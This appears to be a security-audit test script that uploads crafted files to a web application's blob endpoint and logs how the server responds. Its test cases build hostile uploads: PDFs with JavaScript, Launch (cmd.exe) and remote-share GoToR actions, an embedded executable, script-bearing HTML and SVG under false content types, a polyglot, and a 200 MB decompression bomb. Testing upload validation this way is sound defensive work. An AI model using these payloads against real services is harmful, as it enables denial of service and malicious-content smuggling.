// BS (third audit): what an upload may be. Each file is sent as a seat (the importer) to POST /api/blobs, as the
// browser sends it, and the server's answer recorded. Made here; nothing real.
import zlib from "node:zlib";
import { signIn } from "./lib.mjs";
const BASE = process.env.BASE;
const s = await signIn("e.sokolova@gorizont-trade.ru");
const pdf = (body, extra = "") => {
  const objs = [`<< /Type /Catalog /Pages 2 0 R ${extra} >>`, "<< /Type /Pages /Kids [3 0 R] /Count 1 >>", "<< /Type /Page /Parent 2 0 R /MediaBox [0 0 595 842] /Contents 4 0 R >>", body];
  let out = "%PDF-1.4\n"; const offs = [];
  objs.forEach((o, i) => { offs.push(out.length); out += `${i + 1} 0 obj\n${o}\nendobj\n`; });
  const x = out.length;
  out += `xref\n0 ${objs.length + 1}\n0000000000 65535 f \n${offs.map((o) => `${String(o).padStart(10, "0")} 00000 n \n`).join("")}trailer\n<< /Size ${objs.length + 1} /Root 1 0 R >>\nstartxref\n${x}\n%%EOF\n`;
  return Buffer.from(out, "latin1");
};
const plain = "<< /Length 20 >>\nstream\nBT (x) Tj ET        \nendstream";
const bombData = zlib.deflateSync(Buffer.alloc(200 * 1024 * 1024, 0x20), { level: 9 }); // 200 MB of spaces, ~200 KB compressed
const bomb = Buffer.concat([Buffer.from(`%PDF-1.4\n1 0 obj\n<< /Type /Catalog /Pages 2 0 R >>\nendobj\n2 0 obj\n<< /Type /Pages /Kids [3 0 R] /Count 1 >>\nendobj\n3 0 obj\n<< /Type /Page /Parent 2 0 R /MediaBox [0 0 595 842] /Contents 4 0 R >>\nendobj\n4 0 obj\n<< /Length ${bombData.length} /Filter /FlateDecode >>\nstream\n`, "latin1"), bombData, Buffer.from("\nendstream\nendobj\ntrailer\n<< /Root 1 0 R >>\n%%EOF\n", "latin1")]);
const cases = [
  ["a plain PDF", "application/pdf", pdf(plain)],
  ["PDF with OpenAction JavaScript", "application/pdf", pdf(plain, "/OpenAction << /S /JavaScript /JS (app.alert(1)) >>")],
  ["PDF with #-escaped /J#61vaScript", "application/pdf", pdf(plain, "/OpenAction << /S /J#61vaScript /JS (app.alert(1)) >>")],
  ["PDF with an embedded file", "application/pdf", pdf(plain, "/Names << /EmbeddedFiles << /Names [(a.exe) << /Type /Filespec /EF << /F 4 0 R >> >>] >> >>")],
  ["PDF with a Launch action", "application/pdf", pdf(plain, "/OpenAction << /S /Launch /F (cmd.exe) >>")],
  ["PDF linking a file share (GoToR)", "application/pdf", pdf(plain, "/OpenAction << /S /GoToR /F (\\\\\\\\evil\\\\share\\\\a.pdf) >>")],
  ["HTML sent as application/pdf", "application/pdf", Buffer.from("<html><script>alert(document.cookie)</script></html>")],
  ["SVG with a script sent as image/png", "image/png", Buffer.from('<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>')],
  ["an .exe (MZ) sent as application/pdf", "application/pdf", Buffer.concat([Buffer.from("MZ"), Buffer.alloc(1000)])],
  ["a polyglot: %PDF after 900 bytes of HTML", "application/pdf", Buffer.concat([Buffer.from("<html><script>alert(1)</script>".padEnd(900)), pdf(plain)])],
  ["an empty body", "application/pdf", Buffer.alloc(0)],
  ["26 MB", "application/pdf", Buffer.concat([pdf(plain), Buffer.alloc(26 * 1024 * 1024)])],
  [`a page content bomb (${bombData.length} B, 200 MB inflated)`, "application/pdf", bomb],
];
for (const [name, type, body] of cases) {
  const t = Date.now();
  const r = await fetch(BASE + "/api/blobs", { method: "POST", headers: { cookie: s.jar.header(BASE), "x-sila-csrf": s.csrf, "content-type": type }, body }).catch((e) => ({ status: e.message, text: async () => "" }));
  console.log(`${name.padEnd(48)} -> ${r.status} ${(await r.text()).slice(0, 110)} (${Date.now() - t} ms)`);
  if (name.startsWith("a page content bomb") && r.status === 201) globalThis.bombSha = JSON.parse(await (await fetch(BASE + "/api/blobs", { method: "POST", headers: { cookie: s.jar.header(BASE), "x-sila-csrf": s.csrf, "content-type": type }, body })).text()).sha256;
}
if (globalThis.bombSha) {
  const t = Date.now();
  const r = await s.post("/api/reader/read", { sha256: globalThis.bombSha });
  console.log(`the reader on the bomb -> ${r.status} ${JSON.stringify(r.body).slice(0, 120)} (${Date.now() - t} ms)`);
  const sp = await s.post("/api/blobs/split", { sha256: globalThis.bombSha, parts: [{ from: 1, to: 1 }, { from: 1, to: 1 }] });
  console.log(`split of the bomb -> ${sp.status} ${JSON.stringify(sp.body).slice(0, 100)}`);
}
